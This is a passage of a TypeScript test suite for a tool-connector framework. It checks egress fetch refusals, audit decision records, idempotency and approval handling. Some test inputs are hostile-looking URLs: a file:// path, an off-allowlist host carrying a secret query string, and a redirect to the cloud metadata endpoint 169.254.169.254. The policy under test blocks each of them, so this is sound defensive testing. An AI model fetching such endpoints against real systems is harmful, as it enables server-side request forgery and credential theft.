    ['scheme', 'EGRESS_SCHEME_NOT_ALLOWED', 'api.example.com', 0, 0],
    ['host', 'EGRESS_HOST_NOT_DECLARED', 'other.example.com', 0, 0],
    ['redirect-url', 'EGRESS_REDIRECT_URL_INVALID', null, 1, 1],
    [
      'redirect-scheme',
      'EGRESS_REDIRECT_SCHEME_NOT_ALLOWED',
      'api.example.com',
      1,
      1,
    ],
    ['redirect-host', 'EGRESS_REDIRECT_HOST_DENIED', 'other.example.com', 1, 1],
    ['opaque', 'EGRESS_REDIRECT_UNVERIFIABLE', 'api.example.com', 1, 1],
    ['limit', 'EGRESS_REDIRECT_LIMIT_EXCEEDED', 'api.example.com', 21, 21],
    ['body', 'EGRESS_REDIRECT_BODY_UNREPLAYABLE', 'api.example.com', 1, 1],
  ] as const)('retains the %s refusal code and releases each discarded response', async (scenario, code, host, hop, requests) => {
    const cancel = vi.fn();
    const audit = new AuditLogger();
    const location =
      scenario === 'redirect-url'
        ? 'https://['
        : scenario === 'redirect-scheme'
          ? 'file://api.example.com/private-path'
          : scenario === 'redirect-host'
            ? 'https://other.example.com/private-path?secret=private-query'
            : 'https://api.example.com/next';
    const fetch = vi.fn(async () => ({
      status: scenario === 'opaque' ? 0 : 307,
      headers: { get: () => location },
      body: { cancel },
    }));
    const tool = createConnector({
      id: 'taxonomy.fetch',
      description: 'Observe fetch refusal',
      permissions: { sideEffect: 'read', egress: ['api.example.com'] },
      policies: { audit, fetch },
      execute: async (_input, _context, runtime) =>
        runtime.fetch(
          scenario === 'input'
            ? ({} as never)
            : scenario === 'url'
              ? 'https://['
              : scenario === 'scheme'
                ? 'file://api.example.com/private-path'
                : scenario === 'host'
                  ? 'https://other.example.com/private-path?secret=private-query'
                  : 'https://api.example.com/start',
          scenario === 'body'
            ? { method: 'POST', body: { getReader() {} } }
            : undefined,
        ),
    });
    const error = await run(tool, {}).catch((failure: unknown) => failure);
    expect(error).toBeInstanceOf(ConnectorPolicyError);
    expect(error).toMatchObject({
      code,
      policyKind: 'egress-fetch',
      retryable: false,
      details: { host, hop },
    });
    expect((error as Error).message).not.toContain('undefined');
    expect(exposedErrorText(error)).not.toContain('private-path');
    expect(exposedErrorText(error)).not.toContain('private-query');
    expect(fetch).toHaveBeenCalledTimes(requests);
    expect(cancel).toHaveBeenCalledTimes(requests);
    expect(audit.events()).toMatchObject([
      {
        decision: 'denied',
        decisionCode: code,
        policyKind: 'egress-fetch',
        retryable: false,
        detail: { host, hop },
      },
    ]);
  });

  it('refuses a redirect mode from JSON before the base fetch and audits the denial', async () => {
    // #given
    const audit = new AuditLogger();
    const fetch = vi.fn(async () => ({
      status: 302,
      headers: { get: () => 'http://169.254.169.254/latest/meta-data/' },
    }));
    const tool = createConnector({
      id: 'taxonomy.redirect',
      description: 'Forward fetch options from data',
      permissions: { sideEffect: 'read', egress: ['api.example.com'] },
      policies: { audit, fetch },
      execute: async (_input, _context, runtime) =>
        runtime.fetch(
          'https://api.example.com/start',
          JSON.parse('{"redirect":["follow"]}'),
        ),
    });
    // #when
    const error = await run(tool, {}).catch((failure: unknown) => failure);
    // #then
    expect(error).toBeInstanceOf(ConnectorPolicyError);
    expect(error).toMatchObject({
      code: 'EGRESS_INPUT_INVALID',
      policyKind: 'egress-fetch',
      retryable: false,
      details: { host: 'api.example.com', hop: 0 },
    });
    expect(fetch).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'denied',
        decisionCode: 'EGRESS_INPUT_INVALID',
        policyKind: 'egress-fetch',
        retryable: false,
        detail: { host: 'api.example.com', hop: 0 },
      },
    ]);
  });
});

describe('successful connector decision records', () => {
  it('keeps authorization, approval, takeover and outcome records distinct', async () => {
    const audit = new AuditLogger();
    const store = {
      get: () => undefined,
      inspect: () => ({ state: 'absent' as const }),
      reserve: () => ({
        state: 'reserved' as const,
        token: 'lease',
        tookOver: true,
      }),
      put() {},
      release() {},
    };
    const tool = createConnector({
      id: 'taxonomy.allowed',
      description: 'Exercise approval and takeover',
      permissions: {
        sideEffect: 'destructive',
        requiredPermissions: ['contacts.write'],
        idempotencyKey: true,
      },
      policies: {
        audit,
        idempotencyStore: store,
      },
      execute: async () => 'completed',
    });
    await expect(
      run(
        tool,
        {},
        makeContext({
          idempotencyKey: 'k1',
          approved: ['taxonomy.allowed'],
          principalPermissions: {
            permissions: ['contacts.write'],
            policyVersion: 'v7',
          },
        }),
      ),
    ).resolves.toBe('completed');
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.authorize',
        decisionCode: 'PERMISSION_GRANTED',
        policyKind: 'required-permissions',
        retryable: false,
      },
      {
        action: 'connector.approval',
        decisionCode: 'APPROVAL_GRANTED',
        policyKind: 'write-permissions',
        retryable: false,
      },
      {
        action: 'connector.execute',
        decisionCode: 'IDEMPOTENCY_TAKEOVER',
        policyKind: 'idempotency',
        retryable: false,
      },
      {
        action: 'connector.execute',
        decisionCode: 'CONNECTOR_ALLOWED',
        policyKind: 'execution',
        retryable: false,
      },
    ]);
  });

  it('records successful dry-run and replay with the same outcome code', async () => {
    const audit = new AuditLogger();
    const execute = vi.fn(async () => 'completed');
    const tool = createConnector({
      id: 'taxonomy.results',
      description: 'Observe successful outcomes',
      permissions: { sideEffect: 'read', idempotencyKey: true, dryRun: true },
      policies: { audit, idempotencyStore: new InMemoryIdempotencyStore() },
      execute,
      dryRunExecute: async () => 'simulated',
    });
    await expect(run(tool, {}, makeContext({ dryRun: true }))).resolves.toBe(
      'simulated',
    );
    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'k1' })),
    ).resolves.toBe('completed');
    await expect(
      run(tool, {}, makeContext({ idempotencyKey: 'k1' })),
    ).resolves.toBe('completed');
    expect(execute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toMatchObject([
      {
        decisionCode: 'CONNECTOR_ALLOWED',
        retryable: false,
        detail: { dryRun: true },
      },
      { decisionCode: 'CONNECTOR_ALLOWED', retryable: false },
      {
        decisionCode: 'CONNECTOR_ALLOWED',
        retryable: false,
        detail: { replayed: true },
      },
    ]);
  });
});

describe('audit observer isolation during connector settlement', () => {
  function failingAudit(): AuditLogger {
    return new AuditLogger({
      sink: () => {
        throw new Error('sink failure');
      },
      onSinkError: () => {
        throw new Error('observer failure');
      },
    });
  }

  it('returns a completed atomic result and retains its reservation after commit and observer failures', async () => {
    const store = new InMemoryIdempotencyStore();
    vi.spyOn(store, 'put').mockRejectedValue(new Error('commit failure'));
    const release = vi.spyOn(store, 'release');
    const execute = vi.fn(async () => ({ receipt: 'completed' }));
    const audit = failingAudit();
    const connector = createConnectorBase({
      id: 'audit.atomic-result',
      description: 'Local effect counter',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: {
        audit,
        idempotencyStore: store,
        idempotencyKeyMigration: 'legacy-writers-drained',
      },
      execute,
    });
    const requestContext = new RequestContext();
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'same-operation');
    await expect(
      invokeConnector(connector, {}, { requestContext }),
    ).resolves.toEqual({ receipt: 'completed' });
    await expect(
      invokeConnector(connector, {}, { requestContext }),
    ).rejects.toMatchObject({
      code: 'IDEMPOTENCY_CONFLICT',
      retryable: true,
    });
    expect(execute).toHaveBeenCalledTimes(1);
    expect(release).not.toHaveBeenCalled();
    expect(
      audit.events().map((event) => [event.decisionCode, event.retryable]),
    ).toEqual([
      ['STORE_COMMIT_FAILED', false],
      ['CONNECTOR_ALLOWED', false],
      ['IDEMPOTENCY_CONFLICT', true],
    ]);
  });

  it('returns a completed non-atomic result after commit and observer failures', async () => {
    const execute = vi.fn(async () => ({ receipt: 'completed' }));
    const audit = failingAudit();
    const connector = createConnectorBase({
      id: 'audit.non-atomic-result',
      description: 'Local effect counter',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: {
        audit,
        idempotencyKeyMigration: 'legacy-writers-drained',
        idempotencyStore: {
          get: async () => undefined,
          put: async () => {
            throw new Error('commit failure');
          },
        },
      },
      execute,
    });
    const requestContext = new RequestContext();
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'operation');
    await expect(
      invokeConnector(connector, {}, { requestContext }),
    ).resolves.toEqual({ receipt: 'completed' });
    expect(execute).toHaveBeenCalledTimes(1);
    expect(
      audit.events().map((event) => [event.decisionCode, event.retryable]),
    ).toEqual([
      ['STORE_COMMIT_FAILED', false],
      ['CONNECTOR_ALLOWED', false],
    ]);
  });

  it('preserves the original failure when reservation release and its observer fail', async () => {
    const store = new InMemoryIdempotencyStore();
    const release = vi
      .spyOn(store, 'release')
      .mockRejectedValue(new Error('release failure'));
    const original = new Error('original execution failure');
    const execute = vi.fn(async () => {
      throw original;
    });
    const audit = failingAudit();
    const connector = createConnectorBase({
      id: 'audit.release-failure',
      description: 'Local failing execution',
      permissions: { sideEffect: 'read', idempotencyKey: true },
      policies: {
        audit,
        idempotencyStore: store,
        idempotencyKeyMigration: 'legacy-writers-drained',
      },
      execute,
    });
    const requestContext = new RequestContext();
    requestContext.set(IDEMPOTENCY_KEY_CONTEXT_KEY, 'operation');
    await expect(
      invokeConnector(connector, {}, { requestContext }),
    ).rejects.toBe(original);
    expect(execute).toHaveBeenCalledTimes(1);
    expect(release).toHaveBeenCalledTimes(1);
    expect(
      audit.events().map((event) => [event.decisionCode, event.retryable]),
    ).toEqual([
      ['STORE_RELEASE_FAILED', false],
      ['CONNECTOR_EXECUTION_FAILED', false],
    ]);
  });
});
